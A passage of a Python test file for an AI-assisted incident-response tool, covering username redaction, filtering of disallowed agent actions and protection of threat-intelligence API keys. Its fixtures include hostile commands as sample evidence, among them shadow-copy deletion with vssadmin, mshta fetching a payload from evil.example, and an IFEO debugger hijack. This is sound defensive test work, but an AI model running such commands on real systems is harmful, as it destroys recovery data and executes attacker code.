                    "is_suspicious": False,
                },
            ],
        },
        "anomaly_scan": {
            "total_processes_inspected": 42,
            "high_risk_count": 1,
            "medium_risk_count": 0,
            "low_risk_count": 0,
            "findings": [
                {
                    "severity": "Critical",
                    "category": "Persistence",
                    "process_name": "sethc.exe",
                    "pid": None,
                    "reason": "IFEO Debugger hijack configured on critical system/accessibility binary 'sethc.exe'.",
                    "evidence": r"HKLM\...\sethc.exe -> Debugger=C:\Users\SensitiveAnalyst\evil.exe",
                }
            ],
            "persistence_entries": [
                {
                    "name": "sethc.exe",
                    "location": "IFEO Debugger",
                    "command": r"C:\Users\SensitiveAnalyst\evil.exe",
                    "is_suspicious": True,
                },
                {
                    "name": "EvilWmiConsumer",
                    "location": "WMI Event Subscription",
                    "command": r"[CommandLineEventConsumer] C:\Users\SensitiveAnalyst\dropper.exe",
                    "is_suspicious": True,
                },
            ],
        },
        "network_monitor": {
            "is_capturing": False,
            "total_records": 0,
            "unique_external_ips": 0,
            "unique_processes": 0,
            "records": [],
            "listening_ports": [],
            "proxy_dns": {
                "proxy_enabled": True,
                "proxy_server": "10.0.0.99:8080",
                "auto_config_url": "http://mitm.example/wpad.dat",
                "dns_servers": ["1.1.1.1", "8.8.8.8"],
                "is_suspicious": True,
            },
        },
    }

    sanitized = sanitize_triage_payload(raw_payload)
    serialized = json.dumps(sanitized)

    assert "SensitiveAnalyst" not in serialized
    assert r"C:\\Users\\<REDACTED>\\AppData\\Local\\Temp\\evil_byovd.sys" in serialized
    assert r"C:\\Users\\<REDACTED>\\evil.exe" in serialized

    kd = sanitized["signature_check"]["kernel_drivers"]
    assert kd["total_running"] == 2
    assert kd["suspicious_count"] == 1
    assert kd["standard_signed_count"] == 1
    assert len(kd["suspicious_drivers"]) == 1
    assert kd["suspicious_drivers"][0]["name"] == "evil_byovd"

    pdns = sanitized["network_monitor"]["proxy_dns"]
    assert pdns["proxy_enabled"] is True
    assert pdns["proxy_server"] == "10.0.0.99:8080"
    assert pdns["auto_config_url"] == "http://mitm.example/wpad.dat"
    assert pdns["dns_servers"] == ["1.1.1.1", "8.8.8.8"]
    assert pdns["is_suspicious"] is True

    for prompt in (ai_analyst.DFIR_ANALYZE_SYSTEM_PROMPT, ai_analyst.DFIR_CHAT_SYSTEM_PROMPT):
        assert "kernel_drivers" in prompt
        assert "BYOVD" in prompt
        assert "IFEO" in prompt
        assert "Winlogon" in prompt
        assert "proxy_dns" in prompt


def test_autonomous_chat_loop_executes_tool_and_extracts_proposed_actions(monkeypatch):
    calls = {"count": 0}
    tool_invocations: List[Dict[str, Any]] = []

    def fake_execute_tool(tool_name: str, arguments: Dict[str, Any]) -> Dict[str, Any]:
        tool_invocations.append({"tool_name": tool_name, "arguments": arguments})
        return {
            "path": r"C:\Users\<REDACTED>\AppData\Local\Temp\dropper.exe",
            "exists": True,
            "size_bytes": 4096,
            "sha256": "deadbeef" * 8,
            "signature_status": "NotSigned",
            "signer": "",
            "suspicious_indicators": ["URL: http://evil-c2.xyz/beacon", "IPv4: 198.51.100.42"],
        }

    monkeypatch.setattr(ai_analyst, "execute_read_only_tool", fake_execute_tool)

    def handler(url: str, kwargs: Dict[str, Any]):
        calls["count"] += 1
        if calls["count"] == 1:
            # Step 1: Model requests read-only file inspection
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {
                                        "tool_call": {
                                            "name": "inspect_file",
                                            "arguments": {"path": r"C:\Users\Alice\AppData\Local\Temp\dropper.exe"},
                                        }
                                    }
                                )
                            }
                        }
                    ]
                },
            )
        # Step 2: Model synthesizes final verdict + dfir_actions block (including one invalid action that must be filtered)
        final_reply = (
            "Confirmed malicious unsigned binary communicating with `198.51.100.42`.\n\n"
            "```dfir_actions\n"
            + json.dumps(
                [
                    {
                        "action_id": "act-block-1",
                        "action_type": "block_ip_firewall",
                        "title": "Block C2 IP 198.51.100.42",
                        "reason": "Unsigned dropper contains hardcoded C2 IP indicator.",
                        "risk_level": "High",
                        "params": {"ip": "198.51.100.42", "direction": "out"},
                    },
                    {
                        "action_id": "act-bad",
                        "action_type": "run_arbitrary_shell",
                        "title": "Should be stripped",
                        "reason": "Disallowed action type",
                        "risk_level": "High",
                        "params": {"cmd": "calc.exe"},
                    },
                ]
            )
            + "\n```"
        )
        return _DummyResponse(200, {"choices": [{"message": {"content": final_reply}}]})

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "message": "Investigate dropper.exe and tell me if we should block its C2.",
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert calls["count"] == 2
    assert len(tool_invocations) == 1
    assert tool_invocations[0]["tool_name"] == "inspect_file"

    # Verify tool_trace recorded
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].step == 1
    assert parsed.tool_trace[0].tool_name == "inspect_file"
    assert parsed.tool_trace[0].status == "ok"
    assert "NotSigned" in parsed.tool_trace[0].summary

    # Verify proposed_actions extracted and disallowed action filtered out
    assert len(parsed.proposed_actions) == 1
    assert parsed.proposed_actions[0].action_type == "block_ip_firewall"
    assert parsed.proposed_actions[0].params == {"ip": "198.51.100.42", "direction": "out"}
    assert parsed.proposed_actions[0].risk_level == "High"

    # Verify raw dfir_actions block stripped from display reply
    assert "dfir_actions" not in parsed.reply
    assert "198.51.100.42" in parsed.reply

    # Verify second provider call received the tool result in messages
    second_call_msgs = json.dumps(captured[1]["json"]["messages"])
    assert "deadbeef" in second_call_msgs
    assert "evil-c2.xyz" in second_call_msgs


def test_sanitize_triage_payload_includes_credential_protection_and_execution_artifacts():
    raw_payload = {
        "system_info": {
            "credential_protection": {
                "lsass_ppl_enabled": False,
                "credential_guard_enabled": False,
                "wdigest_cleartext_enabled": True,
                "access_restricted": False,
            },
        },
        "anomaly_scan": {
            "total_processes_inspected": 42,
            "high_risk_count": 1,
            "medium_risk_count": 0,
            "low_risk_count": 0,
            "findings": [],
            "persistence_entries": [],
            "execution_artifacts": [
                {
                    "source": "BAM",
                    "timestamp": "2026-11-25 08:15:00",
                    "target": r"C:\Users\SecretVictim\Downloads\mimikatz.exe",
                    "details": "Executed binary no longer exists on disk",
                    "deleted_from_disk": True,
                    "is_suspicious": True,
                    "risk_reason": "Executed binary no longer exists on disk",
                },
                {
                    "source": "Mark of the Web",
                    "timestamp": "2026-11-25 08:10:00",
                    "target": r"C:\Users\SecretVictim\Downloads\invoice.ps1",
                    "details": "https://evil.example/invoice.ps1",
                    "deleted_from_disk": False,
                    "is_suspicious": True,
                    "risk_reason": "Executable/script downloaded from Internet (ZoneId=3)",
                },
            ],
        },
    }

    sanitized = sanitize_triage_payload(raw_payload)
    serialized = json.dumps(sanitized)

    assert "SecretVictim" not in serialized
    assert r"C:\Users\<REDACTED>\Downloads\mimikatz.exe" == sanitized["anomaly_scan"]["execution_artifacts"][0]["target"]
    assert sanitized["system_info"]["credential_protection"]["wdigest_cleartext_enabled"] is True
    assert sanitized["system_info"]["credential_protection"]["lsass_ppl_enabled"] is False
    assert len(sanitized["anomaly_scan"]["execution_artifacts"]) == 2
    assert sanitized["anomaly_scan"]["execution_artifacts"][0]["deleted_from_disk"] is True
    assert "https://evil.example/invoice.ps1" in sanitized["anomaly_scan"]["execution_artifacts"][1]["details"]

    for prompt in (ai_analyst.DFIR_ANALYZE_SYSTEM_PROMPT, ai_analyst.DFIR_CHAT_SYSTEM_PROMPT):
        assert "credential_protection" in prompt
        assert "execution_artifacts" in prompt


def test_autonomous_loop_invokes_inspect_dns_cache_and_preserves_mitre_techniques(monkeypatch):
    from backend.modules import agent_tools

    # 1. Verify sanitize_triage_payload preserves mitre_techniques on findings and event_logs
    raw_triage = {
        "anomaly_scan": {
            "total_processes_inspected": 12,
            "high_risk_count": 1,
            "medium_risk_count": 0,
            "low_risk_count": 0,
            "findings": [
                {
                    "severity": "Critical",
                    "category": "LOLBin Abuse",
                    "process_name": "vssadmin.exe",
                    "pid": 900,
                    "reason": "Ransomware precursor: vssadmin.exe deleting Volume Shadow Copies.",
                    "evidence": "vssadmin delete shadows /all /quiet",
                    "mitre_techniques": ["T1490"],
                }
            ],
            "persistence_entries": [],
        },
        "event_logs": {
            "hours_scanned": 24,
            "total_events": 1,
            "events": [
                {
                    "timestamp": "2026-11-25 09:00:00",
                    "event_id": 7045,
                    "log_name": "System",
                    "category": "New Service",
                    "severity": "High",
                    "summary": "New service installed: LockerSvc",
                    "details": "ImagePath: C:\\Users\\Alice\\Temp\\locker.exe",
                    "username": "LocalSystem",
                    "source_ip": "",
                    "mitre_techniques": ["T1543.003"],
                }
            ],
        },
    }
    sanitized = sanitize_triage_payload(raw_triage)
    assert sanitized["anomaly_scan"]["findings"][0]["mitre_techniques"] == ["T1490"]
    assert sanitized["event_logs"]["events"][0]["mitre_techniques"] == ["T1543.003"]

    # 2. Verify 8-tool autonomous loop invokes inspect_dns_cache and preserves mitre_techniques in AIAnalyzeResponse
    monkeypatch.setattr(
        agent_tools,
        "inspect_dns_cache",
        lambda keyword="": {
            "source": "Get-DnsClientCache",
            "keyword": keyword,
            "total_matched": 1,
            "returned_count": 1,
            "suspicious_count": 1,
            "entries": [
                {
                    "entry": "c2-node.top",
                    "data": "198.51.100.88",
                    "status": 0,
                    "ttl": 30,
                    "is_suspicious": True,
                    "suspicious_reasons": ["Suspicious TLD (.top)"],
                }
            ],
        },
    )

    turn_counter = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn_counter["n"] += 1
        if turn_counter["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {"tool_call": {"name": "inspect_dns_cache", "arguments": {"keyword": "top"}}}
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {
                "choices": [
                    {
                        "message": {
                            "content": json.dumps(
                                {
                                    "risk_score": 92,
                                    "risk_level": "Critical",
                                    "executive_summary": "Verified ransomware precursor and suspicious DNS cache C2 domain c2-node.top.",
                                    "key_findings": [
                                        {
                                            "title": "[Anomaly + Event Logs] Shadow copy deletion and C2 DNS lookup",
                                            "severity": "Critical",
                                            "explanation": "vssadmin deleted shadow copies alongside suspicious DNS cache entry c2-node.top.",
                                            "mitre_techniques": ["T1490", "T1543.003"],
                                        }
                                    ],
                                    "remediation_steps": [
                                        {
                                            "action": "Isolate the endpoint immediately.",
                                            "command_hint": None,
                                        }
                                    ],
                                }
                            )
                        }
                    }
                ]
            },
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    resp = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "triage_payload": raw_triage,
            "autonomous_mode": True,
        },
    )
    assert resp.status_code == 200
    parsed = AIAnalyzeResponse.model_validate(resp.json())
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "inspect_dns_cache"
    assert parsed.tool_trace[0].status == "ok"
    assert "1 suspicious" in parsed.tool_trace[0].summary
    assert parsed.key_findings[0].mitre_techniques == ["T1490", "T1543.003"]

    # Confirm second provider turn received the DNS cache tool output
    second_turn_payload = json.dumps(captured[1]["json"]["messages"])
    assert "c2-node.top" in second_turn_payload
    assert "inspect_shares_and_pipes" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_browser_extensions" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "enrich_ioc" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL


def test_autonomous_agent_invokes_enrich_ioc_tool_without_leaking_ti_keys(monkeypatch):
    from backend.modules import ioc_enrichment
    from backend.schemas import IOCEnrichResponse, IOCSourceResult

    vt_secret = "vt-ephemeral-ram-key-987654"
    abuse_secret = "abuse-ephemeral-ram-key-123456"
    seen_ti_keys: Dict[str, Any] = {}

    def fake_enrich_ioc(ioc_type: str, value: str, vt_api_key=None, abuseipdb_api_key=None):
        seen_ti_keys["vt_api_key"] = vt_api_key
        seen_ti_keys["abuseipdb_api_key"] = abuseipdb_api_key
        return IOCEnrichResponse(
            ioc_type=ioc_type,
            value=value,
            overall_verdict="Malicious",
            sources=[
                IOCSourceResult(
                    source="AbuseIPDB",
                    status="ok",
                    verdict="Malicious",
                    summary="Abuse confidence 95% (120 reports) | RU - EvilHost",
                    details={"abuse_confidence_score": 95, "total_reports": 120},
                    reference_url=f"https://www.abuseipdb.com/check/{value}",
                )
            ],
            checked_at_utc="2026-11-25T10:30:00+00:00",
        )

    monkeypatch.setattr(ioc_enrichment, "enrich_ioc", fake_enrich_ioc)

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {
                                        "tool_call": {
                                            "name": "enrich_ioc",
                                            "arguments": {"ioc_type": "ip", "value": "198.51.100.77"},
                                        }
                                    }
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {
                "choices": [
                    {
                        "message": {
                            "content": "Threat Intelligence confirms 198.51.100.77 is Malicious (AbuseIPDB 95%)."
                        }
                    }
                ]
            },
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Check if 198.51.100.77 is malicious.",
            "autonomous_mode": True,
            "vt_api_key": vt_secret,
            "abuseipdb_api_key": abuse_secret,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "enrich_ioc"
    assert parsed.tool_trace[0].status == "ok"
    assert "Malicious" in parsed.tool_trace[0].summary
    assert seen_ti_keys == {"vt_api_key": vt_secret, "abuseipdb_api_key": abuse_secret}

    # Verify TI API keys NEVER leak into tool_trace, API response, or LLM messages
    response_json = json.dumps(res.json())
    assert vt_secret not in response_json
    assert abuse_secret not in response_json
    assert "vt_api_key" not in parsed.tool_trace[0].arguments
    assert "abuseipdb_api_key" not in parsed.tool_trace[0].arguments
    second_turn_payload = json.dumps(captured[1]["json"]["messages"])
    assert vt_secret not in second_turn_payload
    assert abuse_secret not in second_turn_payload
    assert "EvilHost" in second_turn_payload


def test_autonomous_agent_invokes_inspect_browser_history_tool_and_masks_paths(monkeypatch):
    from backend.modules import browser_history
    from backend.schemas import BrowserHistoryEntry

    assert "inspect_browser_history" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "10. `inspect_browser_history" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL

    monkeypatch.setattr(
        browser_history,
        "collect_browser_history",
        lambda days=7, limit=200: {
            "entries": [
                BrowserHistoryEntry(
                    title="Fake Invoice Download",
                    url="https://phish-drop.xyz/invoice.zip",
                    domain="phish-drop.xyz",
                    visit_count=1,
                    timestamp="2026-11-25 10:00:00",
                    browser_name="Chrome",
                    profile_name="Default",
                    entry_type="download",
                ),
                BrowserHistoryEntry(
                    title="Local File",
                    url=r"file:///C:/Users/TargetBob/Downloads/invoice.zip",
                    domain="",
                    visit_count=1,
                    timestamp="2026-11-25 10:01:00",
                    browser_name="Chrome",
                    profile_name="Default",
                    entry_type="visit",
                ),
            ],
            "detected_browsers": ["Chrome"],
            "skipped_profiles": [],
            "days_scanned": days,
        },
    )

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {
                                        "tool_call": {
                                            "name": "inspect_browser_history",
                                            "arguments": {"keyword": "invoice", "entry_type": "all", "days": 7},
                                        }
                                    }
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {
                "choices": [
                    {
                        "message": {
                            "content": "Traced invoice.zip download to https://phish-drop.xyz/invoice.zip in Chrome."
                        }
                    }
                ]
            },
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Where did invoice.zip come from?",
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "inspect_browser_history"
    assert parsed.tool_trace[0].status == "ok"
    assert "Chrome" in parsed.tool_trace[0].summary

    second_turn_payload = json.dumps(captured[1]["json"]["messages"])
    assert "phish-drop.xyz" in second_turn_payload
    assert "TargetBob" not in second_turn_payload
    assert "C:/Users/<REDACTED>/Downloads/invoice.zip" in second_turn_payload


def test_autonomous_agent_invokes_inspect_infostealer_indicators_and_masks_paths(monkeypatch):
    from backend.modules import infostealer_scan

    assert "25 safe, read-only Windows forensic" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "11. `inspect_infostealer_indicators" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL

    monkeypatch.setattr(
        infostealer_scan,
        "run_infostealer_full_inspection",
        lambda hours=24: {
            "browser_credential_posture": [
                {
                    "browser_name": "Google Chrome",
                    "engine": "Chromium",
                    "profile_path": r"C:\Users\TargetEve\AppData\Local\Google\Chrome\User Data",
                    "has_login_store": True,
                    "login_store_size_kb": 32.0,
                    "app_bound_encryption": False,
                }
            ],
            "debug_abuse_processes": [
                {
                    "severity": "High",
                    "category": "Credential Theft",
                    "process_name": "chrome.exe",
                    "pid": 7711,
                    "reason": "Remote debugging enabled",
                    "evidence": r"chrome.exe --remote-debugging-port=9222",
                    "mitre_techniques": ["T1555.003", "T1539"],
                }
            ],
            "unauthorized_handle_access": [],
            "staging_artifacts": [
                {
                    "severity": "High",
                    "category": "Credential Theft",
                    "process_name": "Filesystem Staging",
                    "pid": None,
                    "reason": "Passwords.txt detected",
                    "evidence": r"C:\Users\TargetEve\AppData\Local\Temp\Passwords.txt",
                    "mitre_techniques": ["T1555.003", "T1074.001"],
                }
            ],
            "event_log_hits": [],
        },
    )

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {
                                        "tool_call": {
                                            "name": "inspect_infostealer_indicators",
                                            "arguments": {"hours": 24},
                                        }
                                    }
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {
                "choices": [
                    {
                        "message": {
                            "content": "Detected active Chrome remote-debugging abuse and Passwords.txt staging (T1555.003, T1539, T1074.001)."
                        }
                    }
                ]
            },
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Audit browser credential theft and infostealer indicators.",
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "inspect_infostealer_indicators"
    assert parsed.tool_trace[0].status == "ok"
    assert "1 debug abuse" in parsed.tool_trace[0].summary
    assert "1 staging" in parsed.tool_trace[0].summary

    second_turn_content = captured[1]["json"]["messages"][-1]["content"]
    assert "TargetEve" not in second_turn_content
    assert r"C:\\Users\\<REDACTED>\\AppData\\Local\\Temp\\Passwords.txt" in second_turn_content


def test_excluded_false_positives_filtered_and_injected_in_analyze_and_chat(monkeypatch):
    fp_finding = {
        "severity": "High",
        "category": "Credential Theft",
        "process_name": "msedgewebview2.exe",
        "pid": 2048,
        "reason": "Accessed EBWebView storage",
        "evidence": r"C:\Users\AnalystBob\AppData\Local\Microsoft\Olk\EBWebView\Default",
        "known_app_key": "edge_webview2",
    }
    real_finding = {
        "severity": "High",
        "category": "LOLBin Abuse",
        "process_name": "mshta.exe",
        "pid": 8888,
        "reason": "mshta.exe executing remote URL",
        "evidence": "mshta.exe http://evil.example/payload.hta",
    }
    triage_payload = {
        "anomaly_scan": {
            "total_processes_inspected": 120,
            "high_risk_count": 2,
            "medium_risk_count": 0,
            "low_risk_count": 0,
            "findings": [fp_finding, real_finding],
            "persistence_entries": [],
        }
    }
    excluded_fps = [
        {
            "category": "  CREDENTIAL THEFT ",
            "process_name": "MSEDGEWEBVIEW2.EXE",
            "evidence": r"C:\Users\AnalystBob\AppData\Local\Microsoft\Olk\EBWebView\Default",
        }
    ]

    # 1. Direct sanitize_triage_payload check
    sanitized = sanitize_triage_payload(triage_payload, excluded_false_positives=excluded_fps)
    anom = sanitized["anomaly_scan"]
    assert len(anom["findings"]) == 1
    assert anom["findings"][0]["process_name"] == "mshta.exe"
    assert anom["high_risk_count"] == 1

    # 2. End-to-end /api/v1/ai/analyze and /api/v1/ai/chat verification
    analyze_json = {
        "risk_score": 70,
        "risk_level": "High",
        "executive_summary": "mshta.exe remote execution detected.",
        "key_findings": [
            {
                "title": "[Anomaly] mshta.exe Remote Payload",
                "severity": "High",
                "explanation": "mshta.exe fetched remote HTA.",
                "mitre_techniques": ["T1218.005"],
            }
        ],
        "remediation_steps": [],
    }

    def handler(url: str, kwargs: Dict[str, Any]):
        body = kwargs.get("json") or {}
        if "messages" in body and len(body["messages"]) > 1 and "full 5-module" in body["messages"][1]["content"].lower():
            return _DummyResponse(200, {"choices": [{"message": {"content": json.dumps(analyze_json)}}]})
        return _DummyResponse(200, {"choices": [{"message": {"content": "Only mshta.exe is actionable."}}]})

    captured = _patch_httpx_post(monkeypatch, handler)

    res_analyze = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "triage_payload": triage_payload,
            "autonomous_mode": False,
            "excluded_false_positives": excluded_fps,
        },
    )
    assert res_analyze.status_code == 200
    AIAnalyzeResponse.model_validate(res_analyze.json())

    analyze_sys = captured[0]["json"]["messages"][0]["content"]
    analyze_user = captured[0]["json"]["messages"][1]["content"]
    assert "msedgewebview2.exe" not in analyze_user
    assert "mshta.exe" in analyze_user
    assert "explicitly marked these 1 findings as False Positive" in analyze_sys
    assert "do NOT raise alerts, MITRE mappings, or containment/kill_process" in analyze_sys
    assert "AnalystBob" not in analyze_sys
    assert r"C:\Users\<REDACTED>\AppData\Local\Microsoft\Olk\EBWebView\Default" in analyze_sys
    assert "Antigravity.exe" in analyze_sys and "kill_process" in analyze_sys

    res_chat = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Summarize the active high-risk findings.",
            "triage_context": triage_payload,
            "autonomous_mode": False,
            "excluded_false_positives": excluded_fps,
        },
    )
    assert res_chat.status_code == 200
    AIChatResponse.model_validate(res_chat.json())

    chat_sys = captured[1]["json"]["messages"][0]["content"]
    assert "explicitly marked these 1 findings as False Positive" in chat_sys
    assert "do NOT raise alerts, MITRE mappings, or containment/kill_process" in chat_sys
    assert "AnalystBob" not in chat_sys
    # Excluded finding must not appear inside the JSON triage context findings array
    ctx_part = chat_sys.split("Sanitized Host Triage Context:")[1].split("## Analyst-Confirmed Excluded False Positives")[0]
    assert "msedgewebview2.exe" not in ctx_part
    assert "mshta.exe" in ctx_part


def test_autonomous_agent_invokes_inspect_process_memory_and_proposes_dump_before_kill(monkeypatch):
    from backend.modules import memory_scan

    # Verify protocol documents 13 tools + inspect_process_memory + dump_process_memory before kill_process
    assert "25 safe, read-only" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_process_memory" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "dump_process_memory" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "BEFORE `kill_process`" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL

    monkeypatch.setattr(
        memory_scan,
        "inspect_single_process_memory",
        lambda pid: {
            "pid": pid,
            "process_name": "cryptor.exe",
            "exe_path": r"C:\Users\VictimZoe\AppData\Local\Temp\cryptor.exe",
            "status": "inspected",
            "rwx_private_count": 3,
            "unbacked_pe_count": 1,
            "ransomware_indicators": [
                {
                    "category": "Ransom Note Marker",
                    "pattern": "encrypted_files_banner",
                    "snippet": "YOUR FILES ARE ENCRYPTED",
                    "mitre": ["T1486"],
                }
            ],
            "severity": "High",
            "mitre_techniques": ["T1055", "T1620", "T1486"],
        },
    )

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {
                                        "tool_call": {
                                            "name": "inspect_process_memory",
                                            "arguments": {"pid": 7788},
                                        }
                                    }
                                )
                            }
                        }
                    ]
                },
            )
        final_reply = (
            "Confirmed active ransomware & reflective PE in `cryptor.exe` (PID 7788). "
            "Dump memory first to preserve volatile keys before terminating.\n\n"
            "```dfir_actions\n"
            + json.dumps(
                [
                    {
                        "action_id": "act-dump-1",
                        "action_type": "dump_process_memory",
                        "title": "Dump cryptor.exe (PID 7788) RAM before kill",
                        "reason": "Preserve volatile ransomware keys and unpacked reflective PE.",
                        "risk_level": "Medium",
                        "params": {"pid": 7788, "process_name": "cryptor.exe"},
                    },
                    {
                        "action_id": "act-kill-2",
                        "action_type": "kill_process",
                        "title": "Terminate cryptor.exe (PID 7788)",
                        "reason": "Stop active file encryption after MiniDump capture.",
                        "risk_level": "High",
                        "params": {"pid": 7788, "process_name": "cryptor.exe"},
                    },
                ]
            )
            + "\n```"
        )
        return _DummyResponse(200, {"choices": [{"message": {"content": final_reply}}]})

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "message": "Investigate suspected ransomware process PID 7788.",
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "inspect_process_memory"
    assert parsed.tool_trace[0].status == "ok"
    assert "1 unbacked PE" in parsed.tool_trace[0].summary
    assert "1 ransomware hits" in parsed.tool_trace[0].summary

    # Verify both dump_process_memory and kill_process were extracted in order
    assert [a.action_type for a in parsed.proposed_actions] == ["dump_process_memory", "kill_process"]
    assert parsed.proposed_actions[0].params == {"pid": 7788, "process_name": "cryptor.exe"}

    # Verify username was redacted in tool result sent back to LLM
    second_turn_content = captured[1]["json"]["messages"][-1]["content"]
    assert "VictimZoe" not in second_turn_content
    assert r"C:\\Users\\<REDACTED>\\AppData\\Local\\Temp\\cryptor.exe" in second_turn_content


def test_autonomous_agent_invokes_inspect_lsass_and_edr_integrity(monkeypatch):
    from backend.modules import lsass_edr_audit

    assert "25 safe, read-only" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_lsass_and_edr_integrity" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_lsass_and_edr_integrity" in ai_analyst.AUTONOMOUS_ANALYZE_DIRECTIVE

    monkeypatch.setattr(
        lsass_edr_audit,
        "run_lsass_and_edr_integrity_audit",
        lambda hours=24: {
            "lsa_ssp_findings": [
                {
                    "severity": "High",
                    "category": "LSASS Tampering",
                    "process_name": "evil_ssp.dll",
                    "pid": None,
                    "reason": "Non-standard LSA package registered.",
                    "evidence": r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages = evil_ssp.dll",
                    "mitre_techniques": ["T1547.005", "T1003.001"],
                }
            ],
            "mdmp_dump_remnants": [
                {
                    "severity": "High",
                    "category": "Credential Theft",
                    "process_name": "cache.tmp",
                    "pid": None,
                    "reason": "Disguised MiniDump detected.",
                    "evidence": r"C:\Users\VictimFrank\AppData\Local\Temp\cache.tmp",
                    "mitre_techniques": ["T1003.001"],
                }
            ],
            "byovd_loaded_drivers": [
                {
                    "severity": "High",
                    "category": "EDR Evasion / BYOVD",
                    "process_name": "RTCore64.sys",
                    "pid": None,
                    "reason": "Known vulnerable BYOVD driver loaded.",
                    "evidence": "Loaded kernel driver: RTCore64.sys",
                    "mitre_techniques": ["T1562.001", "T1068"],
                }
            ],
            "event_log_telemetry": {
                "hours_scanned": hours,
                "sysmon_available": True,
                "sysmon_lsass_access_hits": [
                    {
                        "timestamp": "2026-11-25T10:15:00Z",
                        "event_id": 10,
                        "source_image": r"C:\Users\VictimFrank\Temp\dumper.exe",
                        "target_image": r"C:\Windows\System32\lsass.exe",
                        "granted_access": "0x1010",
                    }
                ],
                "code_integrity_3033_hits": [],
                "edr_service_tampering_hits": [
                    {
                        "timestamp": "2026-11-25T10:20:00Z",
                        "event_id": 7036,
                        "service_name": "CSFalconService",
                        "transition": "Service entered 'stopped' state",
                    }
                ],
            },
            "summary": {
                "lsa_ssp_alert_count": 1,
                "mdmp_remnant_count": 1,
                "byovd_driver_count": 1,
                "sysmon_available": True,
                "sysmon_lsass_access_count": 1,
                "code_integrity_3033_count": 0,
                "edr_service_tampering_count": 1,
            },
        },
    )

    turn = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turn["n"] += 1
        if turn["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {
                                        "tool_call": {
                                            "name": "inspect_lsass_and_edr_integrity",
                                            "arguments": {"hours": 24},
                                        }
                                    }
                                )
                            }
                        }
                    ]
                },
            )
